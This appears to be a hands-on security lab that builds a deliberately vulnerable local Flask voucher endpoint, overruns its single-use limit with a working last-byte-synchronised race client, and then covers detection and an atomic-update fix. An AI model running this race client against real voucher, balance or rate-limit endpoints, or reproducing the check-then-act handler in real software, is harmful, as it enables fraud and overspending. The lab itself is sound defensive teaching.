# Lab: Race Condition Limit Overrun

Redeem a strictly single-use voucher nine times in one burst against a check-then-act endpoint you build yourself, then make the same burst fail by moving the check into the write.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Business Logic and Race Conditions · **Target:** self-hosted Flask + SQLite shop (`shop.py`, written below) · **Difficulty:** Advanced · **Time:** ~60 min · **OWASP:** A04:2021

---

## Objective

A limit overrun is the commonest exploitable race in web applications, and the hardest to demonstrate on a shared public target — a successful exploit *consumes real state*, so someone else has usually spent the voucher already. Building the target locally solves that. By the end you will have:

1. Written an endpoint whose check and act are separate statements, and confirmed it behaves correctly under sequential traffic.
2. Attacked it with naive parallelism and measured a weak, unreliable result.
3. Attacked it with **last-byte synchronisation** and measured a strong, reproducible one.
4. Credited an account **180** units from a voucher worth **20**.
5. Read the server access log as a defender would and identified the anomaly.
6. Applied an atomic conditional update and shown the same attack now yields exactly one success, three runs out of three.

## Prerequisites

- `python3` with `flask` and `requests`. Verified on **Python 3.13.14**, **Flask 3.1.3**, **requests 2.32.5**.
- `curl` for the baseline checks.
- [[Race-Conditions-and-TOCTOU]] for the underlying concept, and [[Limit-Overrun-Races]] for the pattern this lab instantiates.
- Enough shell comfort to run a background process and read its log.

> [!note] Burp Suite and Turbo Intruder are not installed here
> The canonical tool for this attack is **Turbo Intruder**, whose `engine=Engine.BURP2` and
> `gate` mechanism exist precisely to release a batch of requests simultaneously — see
> [[Burp-Turbo-Intruder]] for its scripting model. Burp Suite is **not installed on the authoring
> host**, so this lab uses `python3` and raw sockets instead. That is not a downgrade for learning
> purposes: writing the synchronisation yourself is the only way to understand what Turbo
> Intruder's gate actually does to the wire.

> [!note] Why not the single-packet attack?
> [[Single-Packet-Attack]] is the strongest delivery technique available, but it requires **HTTP/2**
> — it works by withholding the `END_STREAM` frame of many multiplexed streams and releasing them
> together. Flask's development server (Werkzeug) speaks **HTTP/1.1 only**, so h2 multiplexing is
> not available against this target. The correct HTTP/1.1 equivalent is **last-byte
> synchronisation**, which is what step 3 implements: pre-open every connection, send all but the
> final byte, then release the final bytes together. Expect a wider spread than a single packet
> would give — that difference is exactly what the [[Single-Packet-Attack]] note quantifies.

## Environment Setup

### 1. Check the ports are free

```bash
ss -ltnp | grep -E ':(5001|5002)\b' || echo "ports 5001 and 5002 free"
```

Two ports are needed: `5001` for the vulnerable build and `5002` for the fixed one, so you can attack both without restarting anything. (The same port-conflict discipline that moved DVWA to 8081 in [[Lab-DVWA-SQL-Injection]] applies — check first, adjust the scripts if either is taken.)

### 2. Write the vulnerable application

```bash
mkdir -p ~/labs/race-limit && cd ~/labs/race-limit
```

Save as `shop.py`:

```python
#!/usr/bin/env python3
"""Deliberately vulnerable voucher endpoint. Authorised lab use only."""
import os, sqlite3
from flask import Flask, request, jsonify

DB = os.path.join(os.path.dirname(os.path.abspath(__file__)), "shop.db")
app = Flask(__name__)

def db():
    con = sqlite3.connect(DB, timeout=10)
    con.row_factory = sqlite3.Row
    return con

def init():
    con = db()
    con.executescript("""
        DROP TABLE IF EXISTS vouchers;
        DROP TABLE IF EXISTS accounts;
        CREATE TABLE vouchers (code TEXT PRIMARY KEY, value INTEGER, used INTEGER DEFAULT 0);
        CREATE TABLE accounts (user TEXT PRIMARY KEY, credit INTEGER DEFAULT 0);
        INSERT INTO vouchers VALUES ('SAVE20', 20, 0);
        INSERT INTO accounts VALUES ('wiener', 0);
    """)
    con.commit(); con.close()

@app.route("/redeem", methods=["POST"])
def redeem():
    code = (request.json or {}).get("code", "")
    con = db()
    # ---- CHECK ---------------------------------------------------------
    row = con.execute("SELECT value, used FROM vouchers WHERE code = ?", (code,)).fetchone()
    if row is None:
        con.close(); return jsonify(error="no such voucher"), 404
    if row["used"]:
        con.close(); return jsonify(error="voucher already redeemed"), 409
    # ---- ...gap: nothing holds a lock across these two statements ------
    # ---- ACT -----------------------------------------------------------
    con.execute("UPDATE accounts SET credit = credit + ? WHERE user = 'wiener'", (row["value"],))
    con.execute("UPDATE vouchers SET used = 1 WHERE code = ?", (code,))
    con.commit()
    credit = con.execute("SELECT credit FROM accounts WHERE user='wiener'").fetchone()["credit"]
    con.close()
    return jsonify(status="redeemed", value=row["value"], credit=credit)

@app.route("/balance")
def balance():
    con = db()
    credit = con.execute("SELECT credit FROM accounts WHERE user='wiener'").fetchone()["credit"]
    used = con.execute("SELECT used FROM vouchers WHERE code='SAVE20'").fetchone()["used"]
    con.close()
    return jsonify(credit=credit, voucher_used=bool(used))

@app.route("/reset", methods=["POST"])
def reset():
    init(); return jsonify(status="reset")

if __name__ == "__main__":
    init()
    app.run(host="127.0.0.1", port=5001, threaded=True)
```

Two design notes, both load-bearing. `threaded=True` gives the server real concurrency — without it Werkzeug handles one request at a time and no race is possible, which is also worth knowing when a target *appears* immune. A fresh SQLite connection per request separates the check from the act with genuine I/O boundaries, exactly as nearly every ORM-backed handler does. There is **no artificial `sleep()` in this handler**; the window is real.

### 3. Start it and verify the correct behaviour

```bash
python3 shop.py > shop.log 2>&1 &
sleep 2
curl -s http://127.0.0.1:5001/balance; echo
curl -s -X POST http://127.0.0.1:5001/redeem -H 'Content-Type: application/json' -d '{"code":"SAVE20"}'; echo
curl -s -X POST http://127.0.0.1:5001/redeem -H 'Content-Type: application/json' -d '{"code":"SAVE20"}'; echo
```

```text
{"credit":0,"voucher_used":false}
{"credit":20,"status":"redeemed","value":20}
{"error":"voucher already redeemed"}
```

The application is **correct**. That is the entire problem: functional testing passes, code review passes a casual read, and the bug only exists in the presence of concurrency.

---

## Walkthrough

### Step 1 — Establish the sequential control

Before claiming a race, prove the endpoint is not simply broken. Twenty requests, one at a time:

```bash
curl -s -X POST http://127.0.0.1:5001/reset >/dev/null
for i in $(seq 20); do
  curl -s -o /dev/null -w "%{http_code} " -X POST http://127.0.0.1:5001/redeem \
       -H 'Content-Type: application/json' -d '{"code":"SAVE20"}'
done; echo
curl -s http://127.0.0.1:5001/balance; echo
```

```text
200 409 409 409 409 409 409 409 409 409 409 409 409 409 409 409 409 409 409 409 
{"credit":20,"voucher_used":true}
```

One success, nineteen rejections, credit 20 — the evidence that the impact you are about to demonstrate comes from **concurrency**, not a trivially broken check. The request being repeated, in full:

```http
POST /redeem HTTP/1.1
Host: 127.0.0.1:5001
Content-Type: application/json
Content-Length: 18
Connection: close

{"code": "SAVE20"}
```

### Step 2 — Naive parallelism, and why it under-reports

The obvious approach is a thread pool. Save as `naive.py`:

```python
#!/usr/bin/env python3
"""Naive parallel client - no synchronisation. Authorised lab use only."""
import concurrent.futures, requests
URL = "http://127.0.0.1:5001/redeem"
def hit(_): return requests.post(URL, json={"code": "SAVE20"}).status_code
with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
    codes = list(ex.map(hit, range(20)))
print("HTTP 200 redeemed  :", codes.count(200))
print("HTTP 409 rejected  :", codes.count(409))
```

Three consecutive runs, resetting between each:

```text
HTTP 200 redeemed  : 2 HTTP 409 rejected  : 18 {"credit":40,"voucher_used":true}
HTTP 200 redeemed  : 3 HTTP 409 rejected  : 17 {"credit":60,"voucher_used":true}
HTTP 200 redeemed  : 5 HTTP 409 rejected  : 15 {"credit":100,"voucher_used":true}
```

It works — but look at the variance: 2, 3, 5. Each worker connects before sending and the pool starts them staggered, so requests arrive smeared across several milliseconds. Against a narrower window the same client returns 20 rejections and you file "not vulnerable". **Most false negatives in race testing are client-side.**

### Step 3 — Last-byte synchronisation

Remove the connection setup from the timing path. Open every socket first, push all but the final byte of each request, park every thread on a barrier, then write the last bytes together. Save as `lastbyte.py`:

```python
#!/usr/bin/env python3
"""Last-byte-synchronised HTTP/1.1 race client. Authorised lab use only."""
import json, socket, sys, threading

HOST, PORT, N = "127.0.0.1", 5001, 20
BODY = json.dumps({"code": "SAVE20"}).encode()

REQ = (b"POST /redeem HTTP/1.1\r\n"
       b"Host: 127.0.0.1:5001\r\n"
       b"Content-Type: application/json\r\n"
       b"Content-Length: " + str(len(BODY)).encode() + b"\r\n"
       b"Connection: close\r\n\r\n" + BODY)

head, tail = REQ[:-1], REQ[-1:]          # withhold exactly one byte
gate = threading.Barrier(N)
results, lock = [], threading.Lock()

def worker(i):
    s = socket.create_connection((HOST, PORT))
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.sendall(head)                      # everything but the final byte
    gate.wait()                          # all connections warm and parked here
    s.sendall(tail)                      # release
    data = b""
    while True:
        chunk = s.recv(4096)
        if not chunk: break
        data += chunk
    s.close()
    status = data.split(b"\r\n", 1)[0].decode()
    body = data.rsplit(b"\r\n\r\n", 1)[-1].decode().strip()
    with lock: results.append((i, status, body))

threads = [threading.Thread(target=worker, args=(i,)) for i in range(N)]
for t in threads: t.start()
for t in threads: t.join()

ok = [r for r in results if "200" in r[1]]
print("requests sent      :", N)
print("HTTP 200 redeemed  :", len(ok))
print("HTTP 409 rejected  :", len([r for r in results if "409" in r[1]]))
for i, status, body in sorted(ok)[:5]:
    print("  #%-2d %s  %s" % (i, status, body))
```

Three mechanisms do the work, and each maps onto something Turbo Intruder does for you:

| This script | Turbo Intruder equivalent | Purpose |
| --- | --- | --- |
| `socket.create_connection` in every thread before the barrier | connection pool warm-up | Removes TCP handshake latency from the timing path. |
| `TCP_NODELAY` | same, set by the engine | Disables Nagle's algorithm so the one-byte write goes out immediately instead of being coalesced. |
| `threading.Barrier(N)` then `sendall(tail)` | `engine.openGate()` / `gate='race1'` | Releases all requests at one instant. |

The final byte here is the closing `}` of the JSON body. Any byte works as long as the request is genuinely incomplete without it — the server cannot begin processing until `Content-Length` bytes have arrived.

### Step 4 — Fire it

```bash
curl -s -X POST http://127.0.0.1:5001/reset >/dev/null
python3 lastbyte.py
curl -s http://127.0.0.1:5001/balance; echo
```

```text
requests sent      : 20
HTTP 200 redeemed  : 9
HTTP 409 rejected  : 11
  #0  HTTP/1.1 200 OK  {"credit":120,"status":"redeemed","value":20}
  #1  HTTP/1.1 200 OK  {"credit":20,"status":"redeemed","value":20}
  #2  HTTP/1.1 200 OK  {"credit":60,"status":"redeemed","value":20}
  #3  HTTP/1.1 200 OK  {"credit":80,"status":"redeemed","value":20}
  #4  HTTP/1.1 200 OK  {"credit":40,"status":"redeemed","value":20}
{"credit":180,"voucher_used":true}
```

Nine successful redemptions of a single-use voucher, and a final credit of **180** from a voucher worth **20**.

The per-response `credit` values are the instructive part: `#1` reported 20, `#4` reported 40, `#2` reported 60. All nine threads read `used = 0` — they were inside the window together — and each applied its own `credit + 20` on top of whatever the previous winner had committed. The `used` flag was set nine times, always to the same value, so it rejected nobody. One check, nine acts.

### Step 5 — Confirm reproducibility

A single lucky run is not a finding. Three more, resetting between each:

```bash
for i in 1 2 3; do
  curl -s -X POST http://127.0.0.1:5001/reset >/dev/null
  python3 lastbyte.py | sed -n '2p'
  curl -s http://127.0.0.1:5001/balance; echo
done
```

```text
HTTP 200 redeemed  : 8
{"credit":160,"voucher_used":true}
HTTP 200 redeemed  : 9
{"credit":180,"voucher_used":true}
HTTP 200 redeemed  : 10
{"credit":200,"voucher_used":true}
```

Eight to ten successes every time, on loopback with no artificial delay, against the naive client's two to five — **roughly triple the yield** purely from removing client-side jitter. Report the range, not one figure: a race is a probabilistic finding, and saying so is what separates a credible report from a lucky screenshot.

### Step 6 — Where to look for this shape on a real target

The endpoints worth testing are the ones enforcing a countable limit where the count lives in the database rather than in the request:

| Endpoint pattern | Limit being overrun | Impact |
| --- | --- | --- |
| Voucher / promo code redemption | once per code | Free credit, as here. |
| Gift-card or store-credit spend | balance ≥ amount | Negative balance, spend beyond funds. |
| "Invite a friend" / referral bonus | N per account | Unlimited bonuses. |
| Withdrawal / transfer | balance ≥ amount | Classic overdraft. |
| Rate-limited action (OTP verify, login) | N attempts | Extra guesses beyond the lockout — see [[Rate-limiting]]. |
| Adding an item to a limited-stock cart | stock ≥ 1 | Oversell. |
| Applying a role or permission change | one-shot state transition | Multi-step process abuse. |

The tell in code review is always the same: a `SELECT` that makes a decision followed by a separate `UPDATE` that acts on it, with no lock and no condition in the write. [[Business-Logic-Flaw-Taxonomy]] catalogues the family; [[Limit-Overrun-Races]] covers multi-endpoint variants.

---

## Expected Result

> [!success] Limit overrun confirmed
> Twenty last-byte-synchronised `POST /redeem` requests against a voucher marked single-use produced
> **9 × HTTP 200** and 11 × HTTP 409, leaving `{"credit":180,"voucher_used":true}` — nine redemptions
> of a voucher worth 20. Reproduced three further times at 8, 9 and 10 successes. The sequential
> control over the same twenty requests produced exactly **1 × HTTP 200** and credit 20, proving the
> impact comes from concurrency rather than a broken check. After the atomic fix, the identical
> attack produced **1 × HTTP 200 and 19 × HTTP 409 on three runs out of three**.

## Detection

Races are noisy in the access log — but only if the log is read the right way. Here is the tail of the server log captured during a successful attack:

```text
127.0.0.1 - - [20/Aug/2026 16:21:35] "POST /redeem HTTP/1.1" 200 -
127.0.0.1 - - [20/Aug/2026 16:21:35] "POST /redeem HTTP/1.1" 200 -
127.0.0.1 - - [20/Aug/2026 16:21:35] "POST /redeem HTTP/1.1" 200 -
127.0.0.1 - - [20/Aug/2026 16:21:35] "POST /redeem HTTP/1.1" 409 -
127.0.0.1 - - [20/Aug/2026 16:21:35] "POST /redeem HTTP/1.1" 200 -
127.0.0.1 - - [20/Aug/2026 16:21:35] "POST /redeem HTTP/1.1" 200 -
127.0.0.1 - - [20/Aug/2026 16:21:35] "POST /redeem HTTP/1.1" 200 -
127.0.0.1 - - [20/Aug/2026 16:21:35] "POST /redeem HTTP/1.1" 409 -
```

Every request shares the same second. The signals a defender can build on:

| Signal | Detail |
| --- | --- |
| **Repeated 200 on a one-shot operation** | The strongest indicator, and application-specific. "Voucher redeemed" should be emitted once per voucher, ever. Alert on the second. |
| **Timestamp collapse** | Twenty requests to one endpoint in the same second from one source. Second-granularity logs are enough here; millisecond timestamps make it unambiguous. |
| **Burst of concurrent connections** | Twenty simultaneous sockets to one endpoint from one IP is not human behaviour. Visible at the load balancer without touching the application. |
| **Invariant violation** | `SELECT SUM(credit) FROM accounts` against the sum of redeemed voucher values. A nightly reconciliation catches every successful overrun even when the request logs have rotated. |
| **Duplicate ledger entries** | Nine credit rows referencing one voucher id. Financial systems that write an audit row per transaction make this trivial to query. |
| **HTTP/2 stream burst** | On an h2-capable target, many streams completed on one connection within a millisecond — the [[Single-Packet-Attack]] fingerprint. |

Note what is **not** a reliable signal: rate limiting. Most limiters evaluate after the request is accepted and often carry the same check-then-act flaw themselves — see [[Rate-limiting]].

## Remediation

**Make the check and the write a single atomic operation, and let the database enforce it.** The fixed handler:

```python
@app.route("/redeem", methods=["POST"])
def redeem():
    code = (request.json or {}).get("code", "")
    con = db()
    try:
        con.execute("BEGIN IMMEDIATE")                          # take the write lock up front
        cur = con.execute(
            "UPDATE vouchers SET used = 1 WHERE code = ? AND used = 0", (code,))
        if cur.rowcount != 1:                                   # the check IS the write
            con.execute("ROLLBACK")
            return jsonify(error="voucher already redeemed or unknown"), 409
        value = con.execute("SELECT value FROM vouchers WHERE code = ?", (code,)).fetchone()["value"]
        con.execute("UPDATE accounts SET credit = credit + ? WHERE user = 'wiener'", (value,))
        con.execute("COMMIT")
        credit = con.execute("SELECT credit FROM accounts WHERE user='wiener'").fetchone()["credit"]
    finally:
        con.close()
    return jsonify(status="redeemed", value=value, credit=credit)
```

To test it, copy `shop.py` to `shop_fixed.py`, replace the `redeem()` handler with the version above, change `DB` to `shop_fixed.db` and the listener to port `5002`, then point a copy of the client at it.

> [!note] One extra change is required in `db()`
> Python's `sqlite3` module opens connections in a legacy implicit-transaction mode, and issuing
> `BEGIN IMMEDIATE` there raises `sqlite3.OperationalError: cannot start a transaction within a
> transaction`. Add `isolation_level=None` to `sqlite3.connect(...)` in `db()` so the explicit
> `BEGIN IMMEDIATE` / `COMMIT` / `ROLLBACK` statements above are the ones in charge.

```bash
sed 's/5001/5002/g' lastbyte.py > lastbyte_fixed.py
nohup python3 shop_fixed.py > shop_fixed.log 2>&1 &
sleep 2
for i in 1 2 3; do
  curl -s -X POST http://127.0.0.1:5002/reset >/dev/null
  python3 lastbyte_fixed.py | sed -n '2,3p' | tr '\n' ' '
  curl -s http://127.0.0.1:5002/balance; echo
done
```

The same twenty-request burst against the fixed build on port 5002, three runs:

```text
HTTP 200 redeemed  : 1 HTTP 409 rejected  : 19 {"credit":20,"voucher_used":true}
HTTP 200 redeemed  : 1 HTTP 409 rejected  : 19 {"credit":20,"voucher_used":true}
HTTP 200 redeemed  : 1 HTTP 409 rejected  : 19 {"credit":20,"voucher_used":true}
```

Why it holds: `WHERE code = ? AND used = 0` makes the condition part of the write, and the engine serialises writes to that row. Exactly one statement finds `used = 0`; the other nineteen match zero rows and roll back. There is no window because there is no gap between deciding and acting.

The general patterns, in decreasing order of preference:

- **Conditional update plus affected-row count.** `UPDATE ... WHERE <precondition>` then branch on `rowcount`. Works on every SQL engine, requires no extra schema, and is the fix used above.
- **A uniqueness constraint the database enforces.** `UNIQUE (voucher_code, account_id)` on a redemptions table turns a double-spend into an integrity error the application can catch. Preferable when the operation is "at most once" rather than "at most N".
- **`SELECT ... FOR UPDATE`** inside an explicit transaction, on engines that support row locks (PostgreSQL, MySQL/InnoDB), to hold the row across the read-decide-write sequence.
- **Optimistic concurrency with a version column.** `UPDATE ... SET version = version + 1 WHERE id = ? AND version = ?`, retry on zero rows affected. The right shape when the decision needs application logic between read and write.
- **Idempotency keys.** Require a client-supplied key per logical operation, store it uniquely, and return the original result on replay. This also protects against retries and double-clicks, not only deliberate races.
- **Serialise at the queue.** Push the operation onto a per-entity queue so only one worker ever handles a given voucher.

Things that do **not** fix it, and are worth naming because they get proposed: an application-level mutex on a single process (fails the moment you run two workers), a re-check immediately after the write (still two statements), a short random delay (widens or narrows the window, never closes it), and client-side disabling of the submit button.

## Cleanup

```bash
pkill -f 'python3 shop.py'
pkill -f 'python3 shop_fixed.py'
cd ~ && rm -rf ~/labs/race-limit          # removes shop.py, the clients, shop.db and the logs
```

To reset the state between experiments without deleting the code:

```bash
curl -s -X POST http://127.0.0.1:5001/reset
```

```text
{"status":"reset"}
```

`/reset` drops and recreates both tables, so every run starts from `credit: 0, voucher_used: false`. Reset **before** each attempt rather than after — a run starting from polluted state produces numbers you cannot defend in a report.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Every request returns 409 | State left over from a previous run. | `curl -s -X POST http://127.0.0.1:5001/reset` before every attempt. |
| Exactly one 200, every time, on the vulnerable build | `threaded=True` missing, or the server was restarted from an edited file. | Confirm the last line of `shop.py` and that the process running is the one you edited: `pgrep -af shop.py`. |
| `ConnectionRefusedError` from every worker | Server not running, or you are attacking the wrong port. | `pgrep -af shop.py`; check the port in `lastbyte.py` matches. Start with `nohup python3 shop.py > shop.log 2>&1 &`. |
| `database is locked` in the log | SQLite write contention under the burst. | Expected occasionally; `timeout=10` on the connection handles it. Reduce `N` to 10 if it dominates. |
| `threading.BrokenBarrierError` | One worker died before reaching the barrier, so the rest wait forever. | Almost always a failed connect — see the row above. Lower `N` and retry. |
| Zero 200s and zero 409s | All connections failed; the counters only see completed responses. | Read the traceback above the summary; it names the real error. |
| Attack works but the numbers vary wildly run to run | Normal. It is a probabilistic attack. | Run it five times and report the range, as in step 5. |
| Fixed build still shows multiple 200s | You are hitting port 5001, not 5002. | `grep -n PORT lastbyte_fixed.py`; the fixed client must target 5002. |

## References

- PortSwigger Research — Smashing the state machine: the true potential of web race conditions: <https://portswigger.net/research/smashing-the-state-machine>
- PortSwigger Web Security Academy — Race conditions: <https://portswigger.net/web-security/race-conditions>
- CWE-362: Concurrent Execution using Shared Resource with Improper Synchronization ('Race Condition'): <https://cwe.mitre.org/data/definitions/362.html>
- CWE-367: Time-of-check Time-of-use (TOCTOU) Race Condition: <https://cwe.mitre.org/data/definitions/367.html>
- SQLite — Transactions and `BEGIN IMMEDIATE`: <https://www.sqlite.org/lang_transaction.html>
- SQLite — File locking and concurrency: <https://www.sqlite.org/lockingv3.html>
- OWASP Top 10 2021 — A04:2021 Insecure Design: <https://owasp.org/Top10/A04_2021-Insecure_Design/>

## Related

- [[Limit-Overrun-Races]] — the vulnerability pattern this lab instantiates, including multi-endpoint and single-endpoint variants.
- [[Race-Conditions-and-TOCTOU]] — the check-then-act model and where the window comes from.
- [[Single-Packet-Attack]] — the HTTP/2 delivery technique that replaces last-byte synchronisation when the target speaks h2.
- [[Burp-Turbo-Intruder]] — the standard tool for this attack, whose gate mechanism the barrier in `lastbyte.py` reimplements.
- [[Business-Logic-Flaw-Taxonomy]] — the wider family of assumption failures that races belong to.
- [[Business-Logic-Vulnerabilities]] — how to find the endpoints worth racing during black-box testing.
- [[Rate-limiting]] — a control that is both a mitigation candidate and a race target in its own right.
- [[Multi-step-process-with-no-access-control-on-one-step]] — the state-machine cousin, where the flaw is order rather than timing.
- [[Full-Web-Application-Assessment]] — the mini-project where this test becomes one item in a methodology.
- [[Lab-Secure-Code-Review-Walkthrough]] — finding the same check-then-act shape by reading source instead of racing it.
- [[Server-Side-and-Protocol-Flashcards]] — recall drills on race windows, synchronisation and atomic fixes.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
